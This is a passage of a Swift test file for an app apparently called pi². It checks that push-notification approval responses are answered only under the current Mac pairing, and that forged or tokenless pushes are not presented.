        let decoded = try JSONDecoder().decode(PushNoticeRecord.self, from: Data(json.utf8))
        #expect(decoded.pairing == nil)
        // The first check alone refuses it, and forgets it (#1128): not only the second one, before the take.
        let first = try #require(PushNoticeToken.make())
        try records.keep(decoded, as: first)
        let unnamedInfo: [AnyHashable: Any] = [PushUserInfo.need: "n1", PushUserInfo.kind: "approval", PushUserInfo.notice: first]
        let unnamedResponse = PushResponse(action: "deny", userInfo: unnamedInfo, reply: nil)
        #expect(PushNoticeCheck.record(for: unnamedResponse, in: records, pairing: old, now: Date()) == nil)
        #expect(try records.read(first) == nil, "forgotten as it is found")
        try records.keep(decoded, as: first)
        #expect(!(await AppNotifications.presents(unnamedInfo, fromPush: true, records: records, pairing: { old })))
        try records.keep(decoded, as: unnamed)
        await run(
            PushResponse(action: "deny", userInfo: [PushUserInfo.need: "n1", PushUserInfo.kind: "approval", PushUserInfo.notice: unnamed], reply: nil),
            pairing: { old })
        #expect(answers(transport).isEmpty, "a record naming no pairing answered")
        #expect(try records.read(unnamed) == nil)

        // No Mac paired now: nothing.
        await run(response(.deny), pairing: { nil })
        #expect(answers(transport).isEmpty)

        // The pairing ended while the run waited for Face ID, and another began: nothing goes once it opens.
        let paired = Mutex(old)
        let open = Mutex(false)
        let waiting = response(.deny)
        async let waited: Void = run(waiting, pairing: { paired.withLock { $0 } }, isOpen: { open.withLock { $0 } })
        try await Task.sleep(for: .milliseconds(300))
        paired.withLock { $0 = new }
        open.withLock { $0 = true }
        await waited
        #expect(answers(transport).isEmpty, "a record answered under the pairing made while it waited")
        #expect(try records.read(try #require(waiting.notice)) == nil)

        // Under its own pairing, it answers, once.
        await run(response(.deny), pairing: { old })
        #expect(answers(transport).count == 1)
    }

    /// While pi² is in front, a push is presented only with the extension's record of it; the app's own local
    /// notifications always are.
    @Test func onlyAVerifiedPushIsPresentedWhilePiIsInFront() async throws {
        let verified = response(.allowOnce, kind: "approval", need: "n1")
        let shown: [AnyHashable: Any] = [
            PushUserInfo.need: "n1", PushUserInfo.kind: "approval", PushUserInfo.notice: try #require(verified.notice),
        ]
        // The pairing of now is a Keychain read: asked only for a push whose token has the record's shape (#1128).
        var asked = 0
        func presents(_ info: [AnyHashable: Any], fromPush: Bool = true, records: (any PushNoticeRecords)?, pairing: String?) async -> Bool {
            await AppNotifications.presents(info, fromPush: fromPush, records: records, pairing: {
                asked += 1
                return pairing
            })
        }
        #expect(await presents(shown, records: records, pairing: Self.pairing))
        #expect(asked == 1)
        let forged: [AnyHashable: Any] = ["aps": ["alert": "bash: npm test", "category": "pi2.approval"], "need": "n1", "kind": "approval"]
        #expect(!(await presents(forged, records: records, pairing: Self.pairing)))
        #expect(!(await presents([:], records: records, pairing: Self.pairing)), "the placeholder")
        #expect(!(await presents(forged.merging([PushUserInfo.notice: "not-a-token"]) { $1 }, records: records, pairing: Self.pairing)))
        #expect(!(await presents(shown, records: nil, pairing: Self.pairing)))
        #expect(asked == 1, "the pairing was read for a push with no token, or with no records to check")
        #expect(!(await presents(shown, records: records, pairing: nil)), "no pairing now")
        #expect(await presents([:], fromPush: false, records: nil, pairing: nil), "the app's own")
    }
}
